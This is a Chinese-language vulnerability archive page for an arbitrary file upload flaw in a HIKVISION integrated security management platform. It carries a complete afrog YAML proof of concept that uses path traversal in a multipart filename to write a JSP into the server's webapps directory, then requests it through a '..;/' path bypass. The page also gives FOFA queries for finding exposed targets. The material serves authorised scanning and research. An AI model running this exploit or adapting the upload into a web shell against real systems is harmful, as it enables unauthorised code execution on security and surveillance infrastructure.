---
title: 'hikvision-anfang-report-fileupload: HiKVISION 综合安防管理平台 report 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: hikvision
product: hikvision
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-anfang-report-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/pnzhq2S609y1DJr8xdPvj8sn636dwy3D3oPnOzlq6AuOTiLxohribyjG-4GQVxHW6cF52BCzNhXkJ4oj9NYaQl5jTHvvlkFPfAJxylk2DhNI1uXedY3h6YA5CwMRwnNg_8-R_wGCrm4Kr_AmpLgukzAdCSwHXCpp
references:
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20report%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://www.hikvision.com/cn/support/CybersecurityCenter/SecurityNotices/2023-03/
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/HiKVISION%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0report%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://zhuanlan.zhihu.com/p/639514473
- https://github.com/adminlove520/pocWiki/blob/main/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1861.html
- https://www.ddpoc.com/DVB-2023-4871.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/hikvision/hikvision-report-fileupload.yaml
- https://github.com/zan8in/pocwiki/blob/main/HiKVISION_%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://adm8n.github.io/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86isecure%20center%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
---

# hikvision-anfang-report-fileupload: HiKVISION 综合安防管理平台 report 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pnzhq2S609y1DJr8xdPvj8sn636dwy3D3oPnOzlq6AuOTiLxohribyjG-4GQVxHW6cF52BCzNhXkJ4oj9NYaQl5jTHvvlkFPfAJxylk2DhNI1uXedY3h6YA5CwMRwnNg_8-R_wGCrm4Kr_AmpLgukzAdCSwHXCpp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hikvision
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HiKVISION 综合安防管理平台 report接口存在任意文件上传漏洞，攻击者通过构造特殊的请求包可以上传任意文件，获取服务器权限fofa: app="HIKVISION-综合安防管理平台"fofa: title="综合安防管理平台"

## PoC

```yaml
id: hikvision-anfang-report-fileupload

info:
  name: HiKVISION 综合安防管理平台 report 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |
    HiKVISION 综合安防管理平台 report接口存在任意文件上传漏洞，攻击者通过构造特殊的请求包可以上传任意文件，获取服务器权限
    fofa: app="HIKVISION-综合安防管理平台"
    fofa: title="综合安防管理平台"
  tags: hikvision,fileupload
  created: 2023/08/09

set:
  r1: randomLowercase(4)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /svm/api/external/report
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"../../../../../../../../../../../opt/hikvision/web/components/tomcat85linux64.1/webapps/eportal/{{r1}}.jsp\"\r\n\
        Content-Type: application/zip\r\n\
        \r\n\
        <%out.print({{r2}} * {{r3}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"code":') && response.body.bcontains(b'"data":') && response.body.bcontains(b'"msg":')
  r1:
    request:
      method: GET
      path: /portal/ui/login/..;/..;/{{r1}}.jsp
    expression: response.status == 200  && response.body.bcontains(bytes(string(r2 * r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_hikvision-anfang-report-fileupload-hikvision-综合安防管理平台-report-任意文件上传.yaml`](../../pocs/2025/2025_hikvision-anfang-report-fileupload-hikvision-综合安防管理平台-report-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-anfang-report-fileupload.yaml
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20report%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://www.hikvision.com/cn/support/CybersecurityCenter/SecurityNotices/2023-03/
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/HiKVISION%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0report%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://zhuanlan.zhihu.com/p/639514473
- https://github.com/adminlove520/pocWiki/blob/main/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1861.html
- https://www.ddpoc.com/DVB-2023-4871.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/hikvision/hikvision-report-fileupload.yaml
- https://github.com/zan8in/pocwiki/blob/main/HiKVISION_%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://adm8n.github.io/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86isecure%20center%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
